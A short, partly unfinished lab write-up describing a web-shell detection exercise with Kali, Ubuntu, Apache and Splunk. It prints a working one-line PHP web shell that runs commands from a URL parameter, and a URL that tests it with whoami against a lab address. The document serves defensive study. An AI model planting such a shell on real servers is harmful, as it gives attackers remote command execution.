# Web Shell Detection Lab

## Introduction: 

In this lab, I set up an environment with 3 machines. One Windows Machine reading logs trough Splunk and two VMs running Kali and Ubuntu Desktop to simulate the attack and generate the logs. After installing apache and uploading the vulnerable to Unrestricted File Upload web page, I made sure I had access to command line trough http://192.168.56.101/uploads/reverseS.php?cmd=whoami

The web shell uploaded to the server

<?php system($_GET["cmd"]); ?>

## System Info
- Target System: Ubuntu Desktop
- Vulnerability: Unrestricted File Upload
- Server: Apache

## Attack Info
- CVE:
- Entry Method: Web Reverse Shell
- **Files detected: reverseS.php** 

### Summary

#### Resources developed for this lab.

### Timeline

### Conclusion
